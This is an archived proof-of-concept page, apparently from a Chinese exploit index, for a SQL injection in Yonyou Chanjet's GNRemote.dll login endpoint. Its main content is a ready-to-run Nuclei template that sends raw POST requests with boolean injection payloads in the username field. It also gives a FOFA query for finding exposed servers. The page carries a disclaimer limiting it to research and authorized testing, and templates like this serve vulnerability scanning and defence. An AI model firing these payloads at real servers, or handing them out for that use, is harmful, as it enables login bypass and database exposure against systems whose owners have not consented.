---
title: 'chanjet-gnremote-sqli: Changjietong Remote Communication GNRemote.dll - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: Changjietong Remote Communication GNRemote
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/chanjet-gnremote-sqli.yaml
biupoc_url: https://poc.biu.life/ti/bb_5T4B3NWAQPcoxBDkBhbEpLMFAR7oMXSWtWPfg_nWkWJddTI8-sQQFjQruWRGGnX_sDqPFkKGXPixWTbfaaqofqC6r3V2DaZXow4hiC84IxLRWgfxLF7lE_kgfKL8iuw
references:
- https://pentest-tools.com/vulnerabilities-exploits/changjietong-remote-communication-gnremotedll-sql-injection_25855
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/yonyou/chanjet-gnremote-sqli.yaml
- https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/90103c248a2c52bb0a060d0ee95d5a67e4579c3d/docs/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9A%E8%BF%9C%E7%A8%8B%E9%80%9A%20GNRemote.dll%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%94%A8%E5%8F%8B-%E7%95%85%E6%8D%B7%E9%80%9A%E8%BF%9C%E7%A8%8B%E9%80%9A-GNRemote.dll-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# chanjet-gnremote-sqli: Changjietong Remote Communication GNRemote.dll - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bb_5T4B3NWAQPcoxBDkBhbEpLMFAR7oMXSWtWPfg_nWkWJddTI8-sQQFjQruWRGGnX_sDqPFkKGXPixWTbfaaqofqC6r3V2DaZXow4hiC84IxLRWgfxLF7lE_kgfKL8iuw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Changjietong Remote Communication GNRemote
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Chanjetong has a SQL injection vulnerability, which can be used by attackers to obtain sensitive information in the database.

## PoC

```yaml
id: chanjet-gnremote-sqli

info:
  name: Changjietong Remote Communication GNRemote.dll - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    Chanjetong has a SQL injection vulnerability, which can be used by attackers to obtain sensitive information in the database.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/90103c248a2c52bb0a060d0ee95d5a67e4579c3d/docs/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9A%E8%BF%9C%E7%A8%8B%E9%80%9A%20GNRemote.dll%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 2
    fofa-query: body="远程通CHANJET_Remote"
  tags: yonyou,chanjet,sqli,vuln

http:
  - raw:
      - |
        POST /GNRemote.dll?GNFunction=LoginServer&decorator=text_wrap&frombrowser=esl HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Accept-Encoding: gzip

        username=%22'%20or%201%3d1%3b%22&password=%018d8cbc8bfc24f018&ClientStatus=1
      - |
        POST /GNRemote.dll?GNFunction=LoginServer&decorator=text_wrap&frombrowser=esl HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Accept-Encoding: gzip

        username=%22'%20or%201%3d2%3b%22&password=%018d8cbc8bfc24f018&ClientStatus=1

    matchers-condition: and
    matchers:
      - type: word
        part: body_1
        words:
          - "{\"RetCode\":0}"

      - type: word
        part: body_2
        words:
          - "{\"RetCode\":2}"
# digest: 4a0a004730450220583ba27afeb0023550df71bf6f8220ea9b07f83ab927216eb3d59c5c53469aad0221009d1a6c4e053bf673f1ca89704902e2456bc59ab0392c312905dbfae1214df675:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_chanjet-gnremote-sqli-changjietong-remote-communication-gnremote-dll-sql-injection.yaml`](../../pocs/2025/2025_chanjet-gnremote-sqli-changjietong-remote-communication-gnremote-dll-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/chanjet-gnremote-sqli.yaml
- https://pentest-tools.com/vulnerabilities-exploits/changjietong-remote-communication-gnremotedll-sql-injection_25855
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/yonyou/chanjet-gnremote-sqli.yaml
- https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/90103c248a2c52bb0a060d0ee95d5a67e4579c3d/docs/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9A%E8%BF%9C%E7%A8%8B%E9%80%9A%20GNRemote.dll%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%94%A8%E5%8F%8B-%E7%95%85%E6%8D%B7%E9%80%9A%E8%BF%9C%E7%A8%8B%E9%80%9A-GNRemote.dll-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
